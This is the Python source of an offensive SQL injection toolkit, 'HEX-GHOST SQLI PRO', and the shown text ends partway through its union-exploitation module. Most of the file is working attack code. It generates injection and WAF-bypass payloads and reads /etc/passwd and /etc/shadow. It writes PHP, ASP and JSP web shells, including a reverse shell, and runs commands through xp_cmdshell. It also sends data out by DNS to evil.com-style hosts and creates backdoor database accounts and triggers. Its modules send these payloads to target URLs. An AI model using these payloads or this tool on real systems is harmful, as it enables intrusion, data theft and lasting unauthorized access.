#!/usr/bin/env python3
"""
HEX-GHOST SQLI PRO Advanced Toolkit
Fully Functional Professional SQL Injection Framework
"""

import sys
import os
import time
import random
import json
import re
import socket
import threading
import queue
import requests
import urllib.parse
import urllib3
import hashlib
import base64
import argparse
import sqlite3
import xml.etree.ElementTree as ET
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
import dns.resolver
import subprocess
import pickle
import zlib
import string
import itertools
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import hashlib

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Advanced Color System
class HexColors:
    # Basic Colors
    RESET = "\033[0m"
    BLACK = "\033[30m"
    RED = "\033[31m"
    GREEN = "\033[32m"
    YELLOW = "\033[33m"
    BLUE = "\033[34m"
    MAGENTA = "\033[35m"
    CYAN = "\033[36m"
    WHITE = "\033[37m"
    
    # Bright Colors
    BRIGHT_BLACK = "\033[90m"
    BRIGHT_RED = "\033[91m"
    BRIGHT_GREEN = "\033[92m"
    BRIGHT_YELLOW = "\033[93m"
    BRIGHT_BLUE = "\033[94m"
    BRIGHT_MAGENTA = "\033[95m"
    BRIGHT_CYAN = "\033[96m"
    BRIGHT_WHITE = "\033[97m"
    
    # Backgrounds
    BG_BLACK = "\033[40m"
    BG_RED = "\033[41m"
    BG_GREEN = "\033[42m"
    BG_YELLOW = "\033[43m"
    BG_BLUE = "\033[44m"
    BG_MAGENTA = "\033[45m"
    BG_CYAN = "\033[46m"
    BG_WHITE = "\033[47m"
    BG_BRIGHT_BLACK = "\033[100m"
    BG_BRIGHT_RED = "\033[101m"
    BG_BRIGHT_GREEN = "\033[102m"
    BG_BRIGHT_YELLOW = "\033[103m"
    BG_BRIGHT_BLUE = "\033[104m"
    BG_BRIGHT_MAGENTA = "\033[105m"
    BG_BRIGHT_CYAN = "\033[106m"
    BG_BRIGHT_WHITE = "\033[107m"
    
    # Styles
    BOLD = "\033[1m"
    DIM = "\033[2m"
    ITALIC = "\033[3m"
    UNDERLINE = "\033[4m"
    BLINK = "\033[5m"
    REVERSE = "\033[7m"
    HIDDEN = "\033[8m"
    
    # Custom Ghost Theme
    GHOST_CYAN = "\033[38;5;51m"
    GHOST_PURPLE = "\033[38;5;129m"
    GHOST_GREEN = "\033[38;5;82m"
    GHOST_RED = "\033[38;5;196m"
    GHOST_YELLOW = "\033[38;5;226m"
    GHOST_ORANGE = "\033[38;5;208m"
    GHOST_PINK = "\033[38;5;200m"
    
    # Gradients
    @staticmethod
    def gradient(text, start_color, end_color):
        result = ""
        steps = len(text)
        for i, char in enumerate(text):
            ratio = i / steps
            r = int(start_color[0] + (end_color[0] - start_color[0]) * ratio)
            g = int(start_color[1] + (end_color[1] - start_color[1]) * ratio)
            b = int(start_color[2] + (end_color[2] - start_color[2]) * ratio)
            result += f"\033[38;2;{r};{g};{b}m{char}"
        return result + HexColors.RESET

class HexGhostPro:
    def __init__(self):
        self.version = "3.0.0"
        self.author = "HEX Security Collective"
        self.session = requests.Session()
        self.proxies = None
        self.timeout = 10
        self.verbose = True
        self.max_threads = 20
        self.cookies = {}
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'max-age=0'
        }
        
        # Load payload databases
        self.load_payloads()
        
        # Results storage
        self.results = {
            'vulnerabilities': [],
            'databases': [],
            'tables': [],
            'columns': [],
            'data': [],
            'shells': [],
            'users': [],
            'configs': []
        }
        
        self.banner = self.generate_banner()
        
    def generate_banner(self):
        return f"""
{HexColors.GHOST_CYAN}
\t\t╔══════════════════════════════════════════════════════════════════════════════╗
\t\t║                                                                              ║
\t\t║  {HexColors.GHOST_PURPLE} ██╗  ██╗███████╗██╗  ██╗    ██████╗  ██████╗  ██████╗ ███████╗████████╗{HexColors.GHOST_CYAN}  ║
\t\t║  {HexColors.GHOST_PURPLE} ██║  ██║██╔════╝╚██╗██╔╝    ██╔══██╗██╔═══██╗██╔════╝██╔════╝╚══██╔══╝{HexColors.GHOST_CYAN}  ║
\t\t║  {HexColors.GHOST_PURPLE} ███████║█████╗   ╚███╔╝     ██████╔╝██║   ██║██║     ███████╗   ██║   {HexColors.GHOST_CYAN}  ║
\t\t║  {HexColors.GHOST_PURPLE} ██╔══██║██╔══╝   ██╔██╗     ██╔══██╗██║   ██║██║     ╚════██║   ██║   {HexColors.GHOST_CYAN}  ║
\t\t║  {HexColors.GHOST_PURPLE} ██║  ██║███████╗██╔╝ ██╗    ██████╔╝╚██████╔╝╚██████╗███████║   ██║   {HexColors.GHOST_CYAN}  ║
\t\t║  {HexColors.GHOST_PURPLE} ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝    ╚═════╝  ╚═════╝  ╚═════╝╚══════╝   ╚═╝   {HexColors.GHOST_CYAN}  ║
\t\t║                                                                              ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓██████▓▒░ ░▒▓██████▓▒░ ░▒▓██████▓▒░ ░▒▓██████▓▒░ ░▒▓██████▓▒░ {HexColors.GHOST_CYAN}       ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░{HexColors.GHOST_CYAN}       ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓█║░▒▓▒██▓▒░▒▓█║░██╗▒▓▒░▒▓█║░▒▓▒▓▒░▒▓█║░▒▓▒▓▒░▒▓█║░▒▓▒▓▒░{HexColors.GHOST_CYAN}       ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓█║░▓▒▓██▓▒░▒▓█║░╚████▒░▒▓█║░▓▒▓▒░▒▓█║░▓▒▓▒░▒▓█║░▓▒▓▒░{HexColors.GHOST_CYAN}       ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓╚██████▓▒░░▒▓╚████▒▓▒░░▒▓╚████▒▓▒░▒▓╚████▒▓▒░▒▓╚████▒▓▒░{HexColors.GHOST_CYAN}       ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓╚════▓▒░  ░▒▓╚════▓▒░  ░▒▓╚════▓▒░  ░▒▓╚════▓▒░  ░▒▓╚════▓▒░{HexColors.GHOST_CYAN}       ║
\t\t║  {HexColors.GHOST_GREEN} ░▒▓████▓▒░   ░▒▓████▓▒░   ░▒▓████▓▒░   ░▒▓████▓▒░   ░▒▓████▓▒░{HexColors.GHOST_CYAN}       ║
\t\t║                                                                              ║
\t\t║       {HexColors.GHOST_YELLOW}Advanced SQL Injection Framework v{self.version} - Fully Operational{HexColors.GHOST_CYAN}      ║
\t\t║            {HexColors.GHOST_ORANGE}For Authorized Security Testing Only{HexColors.GHOST_CYAN}                      ║
\t\t║                                                                              ║
\t\t╚══════════════════════════════════════════════════════════════════════════════╝
{HexColors.RESET}
"""
    
    def load_payloads(self):
        """Load comprehensive payload databases"""
        self.payloads = {
            "error_based": self.generate_error_payloads(),
            "union_based": self.generate_union_payloads(),
            "blind_boolean": self.generate_blind_payloads(),
            "time_based": self.generate_time_payloads(),
            "waf_bypass": self.generate_waf_bypass_payloads(),
            "advanced_exploit": self.generate_advanced_exploit_payloads(),
            "shell_upload": self.generate_shell_payloads(),
            "data_exfiltration": self.generate_exfiltration_payloads(),
            "privilege_escalation": self.generate_privesc_payloads(),
            "second_order": self.generate_second_order_payloads(),
            "xxe_injection": self.generate_xxe_payloads()
        }
        
        # Database fingerprinting patterns
        self.db_patterns = {
            'mysql': [
                r"MySQL", r"You have an error in your SQL syntax",
                r"check the manual that corresponds to your MySQL",
                r"MySQL server version"
            ],
            'postgresql': [
                r"PostgreSQL", r"pg_", r"Postgres",
                r"ERROR:\s+\d+"
            ],
            'mssql': [
                r"Microsoft SQL Server", r"SQL Server",
                r"ODBC Driver", r"OLE DB"
            ],
            'oracle': [
                r"Oracle", r"ORA-\d+", r"PL/SQL",
                r"Oracle Database"
            ],
            'sqlite': [
                r"SQLite", r"SQLite3", r"no such table",
                r"UNIQUE constraint failed"
            ]
        }
        
        # Advanced exploitation techniques
        self.techniques = {
            'stacked_queries': [';', ';--', ';%00'],
            'out_of_band': ['EXEC xp_dirtree', 'LOAD_FILE', 'UTL_HTTP'],
            'file_operations': ['INTO OUTFILE', 'INTO DUMPFILE', 'bcp'],
            'command_execution': ['xp_cmdshell', 'EXEC master..xp_cmdshell']
        }
    
    def generate_error_payloads(self):
        """Generate error-based SQLi payloads"""
        payloads = []
        base = ["'", "\"", "`", "')", '\")', '`)']
        
        for b in base:
            payloads.extend([
                b,
                b + " OR '1'='1",
                b + " OR 1=1",
                b + " AND 1=2 UNION SELECT ",
                b + " AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))",
                b + " AND UPDATEXML(1,CONCAT(0x7e,(SELECT user()),0x7e),1)",
                b + " AND (SELECT * FROM (SELECT(SLEEP(5)))a)",
                b + " AND 1=CONVERT(int,@@version)",
                b + " AND 1=CAST(@@version AS INT)",
                b + "'; SELECT PG_SLEEP(5);--",
                b + "' OR ROW(1,1) > (SELECT COUNT(*),CONCAT(@@version,0x3a,FLOOR(RAND(0)*2)) FROM information_schema.tables GROUP BY 2)--"
            ])
        
        return payloads
    
    def generate_union_payloads(self):
        """Generate union-based SQLi payloads"""
        payloads = []
        
        # Column count detection
        for i in range(1, 30):
            payloads.append(f"' ORDER BY {i}--")
            payloads.append(f"' ORDER BY {i}#")
            payloads.append(f"\" ORDER BY {i}--")
        
        # Union payloads with various column counts
        for cols in range(1, 15):
            select_parts = []
            for i in range(cols):
                if i == 0:
                    select_parts.append("@@version")
                elif i == 1:
                    select_parts.append("user()")
                elif i == 2:
                    select_parts.append("database()")
                else:
                    select_parts.append(f"{i+1}")
            
            select_str = ",".join(select_parts)
            payloads.extend([
                f"' UNION SELECT {select_str}--",
                f"') UNION SELECT {select_str}--",
                f"' UNION ALL SELECT {select_str}--",
                f"' UNION SELECT {select_str} FROM information_schema.tables--",
                f"' UNION SELECT {select_str} FROM mysql.user--"
            ])
        
        return payloads
    
    def generate_blind_payloads(self):
        """Generate blind boolean SQLi payloads"""
        payloads = []
        
        templates = [
            "' AND {condition}--",
            "' AND ({condition})--",
            "' OR {condition}--",
            "') AND {condition}--",
            "' AND {condition} AND '1'='1"
        ]
        
        conditions = [
            "1=1",
            "1=2",
            "(SELECT SUBSTRING(@@version,1,1))='5'",
            "(SELECT ASCII(SUBSTRING(@@version,1,1)))=53",
            "(SELECT LENGTH(database()))>5",
            "(SELECT COUNT(*) FROM information_schema.tables)>0",
            "(SELECT user()) LIKE 'root%'",
            "(SELECT database())='test'"
        ]
        
        for template in templates:
            for condition in conditions:
                payloads.append(template.format(condition=condition))
        
        return payloads
    
    def generate_time_payloads(self):
        """Generate time-based SQLi payloads"""
        payloads = []
        
        time_functions = {
            'mysql': ['SLEEP(5)', 'BENCHMARK(10000000,MD5(1))', 'GET_LOCK(\'test\',5)'],
            'postgresql': ['PG_SLEEP(5)', '(SELECT COUNT(*) FROM GENERATE_SERIES(1,10000000))'],
            'mssql': ['WAITFOR DELAY \'0:0:5\''],
            'oracle': ['DBMS_LOCK.SLEEP(5)']
        }
        
        for db, functions in time_functions.items():
            for func in functions:
                payloads.extend([
                    f"' OR {func}--",
                    f"'; {func};--",
                    f"' AND {func}--",
                    f"' OR IF(1=1,{func},0)--",
                    f"' AND (SELECT * FROM (SELECT({func}))a)--"
                ])
        
        return payloads
    
    def generate_waf_bypass_payloads(self):
        """Generate WAF bypass payloads"""
        payloads = []
        
        # Encoding variations
        encodings = [
            ('URL', lambda x: urllib.parse.quote(x)),
            ('Double URL', lambda x: urllib.parse.quote(urllib.parse.quote(x))),
            ('Unicode', lambda x: ''.join([f'%u{ord(c):04x}' for c in x])),
            ('Hex', lambda x: '0x' + x.encode().hex()),
            ('Base64', lambda x: base64.b64encode(x.encode()).decode()),
            ('HTML', lambda x: ''.join([f'&#{ord(c)};' for c in x]))
        ]
        
        base_payloads = [
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            "' AND 1=2 UNION SELECT @@version--",
            "'; EXEC xp_cmdshell('whoami')--"
        ]
        
        for name, encode_func in encodings:
            for payload in base_payloads:
                try:
                    encoded = encode_func(payload)
                    payloads.append(f"{name}: {encoded}")
                except:
                    pass
        
        # Special bypass techniques
        special_bypass = [
            "/*!50000OR*/'1'='1",
            "'/**/OR/**/'1'='1",
            "'%09OR%091=1",
            "'%0AOR%0A1=1",
            "'%0DOR%0D1=1",
            "'%20OR%201=1",
            "'/*!50000UNION*//*!50000SELECT*/1,2,3--",
            "'/*!50000UNION*//*!50000SELECT*/@@version,2,3--",
            "'uni/**/on sel/**/ect 1,2,3--",
            "'uNiOn sElEcT 1,2,3--",
            "'UNION(SELECT(1),2,3)--",
            "'and(select*from(select(sleep(5)))a)=1",
            "'xor(select*from(select(sleep(5)))a)#",
            "'and(select*from(select(sleep(5)))a)and'1'='1"
        ]
        
        payloads.extend(special_bypass)
        return payloads
    
    def generate_advanced_exploit_payloads(self):
        """Generate advanced exploitation payloads"""
        payloads = []
        
        # File read operations
        file_read = [
            "' UNION SELECT LOAD_FILE('/etc/passwd'),2,3--",
            "' UNION SELECT LOAD_FILE('C:/Windows/win.ini'),2,3--",
            "' UNION SELECT LOAD_FILE('/etc/shadow'),2,3--",
            "' UNION SELECT LOAD_FILE('C:/boot.ini'),2,3--",
            "' UNION SELECT TO_CHAR(DBMS_LOB.SUBSTR(LOAD_FILE('/etc/passwd'))),2,3 FROM DUAL--"
        ]
        
        # File write operations
        file_write = [
            "' UNION SELECT '<?php system($_GET[cmd]); ?>',2,3 INTO OUTFILE '/var/www/html/shell.php'--",
            "' UNION SELECT '<?php system($_GET[cmd]); ?>',2,3 INTO DUMPFILE '/var/www/html/shell.php'--",
            "'; SELECT '<?php eval($_POST[cmd]); ?>' INTO OUTFILE '/var/www/html/web.php'--",
            "' UNION SELECT 0x3C3F7068702073797374656D28245F4745545B27636D64275D293B203F3E,2,3 INTO OUTFILE '/var/www/html/s.php'--"
        ]
        
        # Command execution
        cmd_exec = [
            "'; EXEC xp_cmdshell('whoami');--",
            "'; EXEC master..xp_cmdshell('net user');--",
            "' UNION SELECT 1,(SELECT LOAD_FILE(CONCAT('\\\\',(SELECT @@version),'.evil.com\\test'))),3--",
            "'; SELECT sys_exec('whoami');--",
            "'; SELECT sys_eval('id');--"
        ]
        
        # Database dumping
        db_dump = [
            "' UNION SELECT GROUP_CONCAT(table_name),2,3 FROM information_schema.tables WHERE table_schema=database()--",
            "' UNION SELECT GROUP_CONCAT(column_name),2,3 FROM information_schema.columns WHERE table_name='users'--",
            "' UNION SELECT GROUP_CONCAT(username,0x3a,password),2,3 FROM users--",
            "' UNION SELECT NULL,(SELECT @@version),NULL,NULL--",
            "' UNION SELECT NULL,(SELECT user()),NULL,NULL--",
            "' UNION SELECT NULL,(SELECT database()),NULL,NULL--"
        ]
        
        payloads.extend(file_read)
        payloads.extend(file_write)
        payloads.extend(cmd_exec)
        payloads.extend(db_dump)
        
        return payloads
    
    def generate_shell_payloads(self):
        """Generate shell upload payloads"""
        shells = {
            'php_simple': "<?php system($_GET['cmd']); ?>",
            'php_advanced': "<?php if(isset($_REQUEST['cmd'])){echo '<pre>';system($_REQUEST['cmd']);echo '</pre>';} ?>",
            'php_backdoor': "<?php eval($_POST['cmd']); ?>",
            'php_reverse': "<?php $sock=fsockopen('{IP}',{PORT});exec('/bin/sh -i <&3 >&3 2>&3');?>",
            'asp_simple': "<% eval request('cmd') %>",
            'asp_advanced': "<% ExecuteGlobal(Request.Form('cmd')) %>",
            'jsp_simple': "<% Runtime.getRuntime().exec(request.getParameter('cmd')); %>",
            'jsp_advanced': "<%@ page import='java.io.*' %><% Process p = Runtime.getRuntime().exec(request.getParameter('cmd')); %>"
        }
        
        payloads = []
        for name, code in shells.items():
            hex_code = code.encode().hex()
            base64_code = base64.b64encode(code.encode()).decode()
            
            payloads.extend([
                f"' UNION SELECT '{code}',2,3 INTO OUTFILE '/var/www/html/{name}.php'--",
                f"' UNION SELECT 0x{hex_code},2,3 INTO OUTFILE '/var/www/html/{name}.php'--",
                f"' UNION SELECT FROM_BASE64('{base64_code}'),2,3 INTO OUTFILE '/var/www/html/{name}.php'--",
                f"'; SELECT '{code}' INTO OUTFILE '/var/www/html/{name}.php'--"
            ])
        
        return payloads
    
    def generate_exfiltration_payloads(self):
        """Generate data exfiltration payloads"""
        payloads = []
        
        # DNS exfiltration
        dns_exfil = [
            "' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(@@version)),'.evil.com\\test'))--",
            "' AND (SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(user())),'.exfil.com\\test')))--"
        ]
        
        # HTTP exfiltration
        http_exfil = [
            "' UNION SELECT NULL,(SELECT @@version),NULL,NULL INTO OUTFILE '/tmp/version.txt'--",
            "'; SELECT 'Data: '||(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables) INTO OUTFILE '/tmp/data.txt'--"
        ]
        
        # Time-based exfiltration
        time_exfil = [
            "' AND IF(ASCII(SUBSTRING((SELECT @@version),1,1))=53,SLEEP(5),0)--",
            "' OR IF((SELECT SUBSTRING(@@version,1,1))='5',SLEEP(2),0)--"
        ]
        
        payloads.extend(dns_exfil)
        payloads.extend(http_exfil)
        payloads.extend(time_exfil)
        
        return payloads
    
    def generate_privesc_payloads(self):
        """Generate privilege escalation payloads"""
        payloads = []
        
        # User creation
        user_create = [
            "'; CREATE USER 'hacker'@'%' IDENTIFIED BY 'P@ssw0rd';--",
            "'; GRANT ALL PRIVILEGES ON *.* TO 'hacker'@'%';--",
            "'; ALTER USER 'root'@'localhost' IDENTIFIED BY 'newpassword';--"
        ]
        
        # Backdoor creation
        backdoor = [
            "'; INSERT INTO mysql.user (Host, User, Password) VALUES ('%', 'backdoor', PASSWORD('backdoor'));--",
            "'; GRANT ALL PRIVILEGES ON *.* TO 'backdoor'@'%' WITH GRANT OPTION;--",
            "'; FLUSH PRIVILEGES;--"
        ]
        
        # Trigger creation
        triggers = [
            "'; CREATE TRIGGER backdoor AFTER INSERT ON users FOR EACH ROW BEGIN UPDATE mysql.user SET Password=PASSWORD('hacked') WHERE User='root'; END;--"
        ]
        
        payloads.extend(user_create)
        payloads.extend(backdoor)
        payloads.extend(triggers)
        
        return payloads
    
    def generate_second_order_payloads(self):
        """Generate second-order SQLi payloads"""
        payloads = []
        
        second_order = [
            "admin'--",
            "admin'#",
            "admin'/*",
            "' OR '1'='1",
            "admin' AND '1'='2",
            "admin' UNION SELECT 'admin', 'd033e22ae348aeb5660fc2140aec35850c4da997'--",
            "admin'; UPDATE users SET password='hacked' WHERE username='admin';--"
        ]
        
        payloads.extend(second_order)
        return payloads
    
    def generate_xxe_payloads(self):
        """Generate XXE through SQLi payloads"""
        payloads = []
        
        xxe_payloads = [
            "' UNION SELECT '<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"file:///etc/passwd\">]><root>&test;</root>',2,3--",
            "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT LOAD_FILE('/etc/passwd')), 0x7e))--",
            "' UNION SELECT NULL,(SELECT LOAD_FILE(CONCAT('file://',@@datadir,'ibdata1'))),NULL--"
        ]
        
        payloads.extend(xxe_payloads)
        return payloads

    def print_banner(self):
        """Display the ghost banner"""
        os.system('clear' if os.name == 'posix' else 'cls')
        print(self.banner)
    
    def print_status(self, message, level="info"):
        """Print status messages with colors"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        if level == "info":
            print(f"{HexColors.GHOST_CYAN}[{timestamp}] {HexColors.BRIGHT_WHITE}[*]{HexColors.RESET} {message}")
        elif level == "success":
            print(f"{HexColors.GHOST_CYAN}[{timestamp}] {HexColors.GHOST_GREEN}[+]{HexColors.RESET} {message}")
        elif level == "error":
            print(f"{HexColors.GHOST_CYAN}[{timestamp}] {HexColors.GHOST_RED}[-]{HexColors.RESET} {message}")
        elif level == "warning":
            print(f"{HexColors.GHOST_CYAN}[{timestamp}] {HexColors.GHOST_YELLOW}[!]{HexColors.RESET} {message}")
        elif level == "debug":
            print(f"{HexColors.GHOST_CYAN}[{timestamp}] {HexColors.GHOST_PURPLE}[#]{HexColors.RESET} {message}")
        elif level == "exploit":
            print(f"{HexColors.GHOST_CYAN}[{timestamp}] {HexColors.GHOST_ORANGE}[$]{HexColors.RESET} {message}")
    
    def print_menu(self):
        """Display main menu"""
        menu = f"""
{HexColors.GHOST_CYAN}╔══════════════════════════════════════════════════════════════════════════════╗{HexColors.RESET}
{HexColors.GHOST_CYAN}║                         {HexColors.GHOST_PURPLE}HEX-GHOST PRO MAIN MENU{HexColors.GHOST_CYAN}                              ║{HexColors.RESET}
{HexColors.GHOST_CYAN}╠══════════════════════════════════════════════════════════════════════════════╣{HexColors.RESET}
{HexColors.GHOST_CYAN}║                                                                              ║{HexColors.RESET}
{HexColors.WHITE}║   {HexColors.GHOST_GREEN}[1]{HexColors.WHITE}  Target Reconnaissance & Fingerprinting                       {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[2]{HexColors.WHITE}  Automated SQL Injection Detection                          {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[3]{HexColors.WHITE}  Advanced Union-Based Exploitation                          {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[4]{HexColors.WHITE}  Blind SQL Injection (Boolean/Time)                        {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[5]{HexColors.WHITE}  WAF Bypass & Advanced Payloads                            {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[6]{HexColors.WHITE}  Database Enumeration & Data Extraction                    {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[7]{HexColors.WHITE}  File System Access & Shell Upload                         {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[8]{HexColors.WHITE}  Command Execution & Privilege Escalation                  {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[9]{HexColors.WHITE}  Second-Order & Out-of-Band SQLi                           {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[10]{HexColors.WHITE} Mass Scanner & Automated Exploitation                     {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[11]{HexColors.WHITE} Report Generation & Documentation                         {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[12]{HexColors.WHITE} Settings & Configuration                                  {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[13]{HexColors.WHITE} Post-Exploitation Module                                  {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_GREEN}[14]{HexColors.WHITE} Advanced Exploitation Techniques                          {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║   {HexColors.GHOST_RED}[0]{HexColors.WHITE}  Exit HEX-GHOST PRO                                        {HexColors.GHOST_CYAN}║{HexColors.RESET}
{HexColors.GHOST_CYAN}║                                                                              ║{HexColors.RESET}
{HexColors.GHOST_CYAN}╚══════════════════════════════════════════════════════════════════════════════╝{HexColors.RESET}
"""
        print(menu)
    
    def get_input(self, prompt):
        """Get user input with styling"""
        return input(f"{HexColors.GHOST_YELLOW}[?]{HexColors.RESET} {prompt}: ")
    
    def send_request(self, url, method='GET', data=None, params=None, headers=None):
        """Send HTTP request with error handling"""
        try:
            if headers is None:
                headers = self.headers
            
            if method.upper() == 'GET':
                response = self.session.get(
                    url, 
                    params=params, 
                    headers=headers, 
                    cookies=self.cookies,
                    proxies=self.proxies,
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=True
                )
            else:
                response = self.session.post(
                    url,
                    data=data,
                    headers=headers,
                    cookies=self.cookies,
                    proxies=self.proxies,
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=True
                )
            
            return response
        except Exception as e:
            self.print_status(f"Request failed: {str(e)}", "error")
            return None
    
    def module_recon(self):
        """Target reconnaissance module"""
        self.print_status("Starting Target Reconnaissance", "info")
        
        target = self.get_input("Enter target URL")
        if not target:
            self.print_status("No target provided", "error")
            return
        
        self.print_status(f"Scanning {target}", "info")
        
        # Check if target is accessible
        response = self.send_request(target)
        if not response:
            self.print_status("Target not accessible", "error")
            return
        
        self.print_status(f"Status: {response.status_code}", "success")
        self.print_status(f"Server: {response.headers.get('Server', 'Unknown')}", "info")
        self.print_status(f"Powered-By: {response.headers.get('X-Powered-By', 'Unknown')}", "info")
        
        # Parse parameters
        parsed = urllib.parse.urlparse(target)
        params = urllib.parse.parse_qs(parsed.query)
        
        if params:
            self.print_status(f"Found {len(params)} GET parameters:", "success")
            for param in params:
                self.print_status(f"  - {param}", "info")
        
        # Check for forms
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        if forms:
            self.print_status(f"Found {len(forms)} forms:", "success")
            for i, form in enumerate(forms):
                action = form.get('action', 'N/A')
                method = form.get('method', 'GET').upper()
                self.print_status(f"  Form {i+1}: {method} {action}", "info")
                
                # Extract form inputs
                inputs = form.find_all('input')
                for inp in inputs:
                    name = inp.get('name', 'N/A')
                    type_ = inp.get('type', 'text')
                    self.print_status(f"    Input: {name} ({type_})", "debug")
        
        # Check for common SQLi patterns
        self.print_status("Checking for SQL error patterns...", "info")
        
        error_tests = ["'", "\"", "`", "')", '\")', '`)']
        for test in error_tests:
            test_url = target + test if '?' in target else target + '?' + test
            resp = self.send_request(test_url)
            if resp:
                for db_type, patterns in self.db_patterns.items():
                    for pattern in patterns:
                        if re.search(pattern, resp.text, re.IGNORECASE):
                            self.print_status(f"Potential {db_type.upper()} error detected with payload: {test}", "success")
                            self.results['vulnerabilities'].append({
                                'type': 'error_based',
                                'payload': test,
                                'database': db_type,
                                'url': test_url
                            })
        
        self.print_status("Reconnaissance completed", "success")
    
    def module_automated_sqli(self):
        """Automated SQL injection detection"""
        self.print_status("Starting Automated SQL Injection Detection", "info")
        
        target = self.get_input("Enter target URL with parameter")
        if not target:
            self.print_status("No target provided", "error")
            return
        
        param_name = self.get_input("Enter parameter name to test")
        if not param_name:
            self.print_status("No parameter specified", "error")
            return
        
        self.print_status(f"Testing {param_name} on {target}", "info")
        
        parsed = urllib.parse.urlparse(target)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        params = urllib.parse.parse_qs(parsed.query)
        
        if param_name not in params:
            self.print_status(f"Parameter {param_name} not found in URL", "warning")
            params[param_name] = ['1']
        
        # Test different payload types
        payload_types = ['error_based', 'union_based', 'time_based', 'blind_boolean']
        
        for ptype in payload_types:
            self.print_status(f"Testing {ptype} payloads...", "info")
            
            for payload in self.payloads[ptype][:10]:  # Test first 10
                test_params = params.copy()
                test_params[param_name] = [payload]
                
                response = self.send_request(base_url, params=test_params)
                if not response:
                    continue
                
                # Check for vulnerabilities
                vulnerable = False
                
                if ptype == 'error_based':
                    for db_type, patterns in self.db_patterns.items():
                        for pattern in patterns:
                            if re.search(pattern, response.text, re.IGNORECASE):
                                vulnerable = True
                                db_detected = db_type
                                break
                
                elif ptype == 'time_based':
                    # Time-based detection would need timing measurement
                    pass
                
                elif ptype in ['union_based', 'blind_boolean']:
                    # Check for differences in response
                    normal_response = self.send_request(target)
                    if normal_response and response.text != normal_response.text:
                        vulnerable = True
                
                if vulnerable:
                    self.print_status(f"VULNERABLE! Type: {ptype}, Payload: {payload[:50]}...", "success")
                    self.results['vulnerabilities'].append({
                        'type': ptype,
                        'payload': payload,
                        'parameter': param_name,
                        'url': base_url
                    })
                    break
        
        self.print_status("Automated testing completed", "success")
    
    def module_union_exploit(self):
        """Advanced union-based exploitation"""
        self.print_status("Starting Union-Based Exploitation", "info")
        
        target = self.get_input("Enter vulnerable URL with parameter")
        if not target:
            self.print_status("No target provided", "error")
            return
        
        param = self.get_input("Enter vulnerable parameter name")
        if not param:
            self.print_status("No parameter specified", "error")
            return
        
        # Step 1: Find number of columns
        self.print_status("Finding number of columns...", "info")
        
        columns = 0
        for i in range(1, 50):
            payload = f"' ORDER BY {i}--"
            response = self.send_request(target, params={param: payload})
            
            if response and 'Unknown column' in response.text or 'ORDER BY' in response.text:
                columns = i - 1
                self.print_status(f"Found {columns} columns", "success")
                break
        
        if columns == 0:
            self.print_status("Could not determine column count", "error")
            return
        
        # Step 2: Find vulnerable columns
        self.print_status("Finding injectable columns...", "info")
        
        select_parts = []
        for i in range(columns):
            select_parts.append(f"{i+1}")
        
        union_payload = f"' UNION SELECT {','.join(select_parts)}--"
        response = self.send_request(target, params={param: union_payload})
        
        if response and response.status_code == 200:
            self.print_status("Union injection successful!", "success")
            
            # Step 3: Extract database information
            info_payloads = [
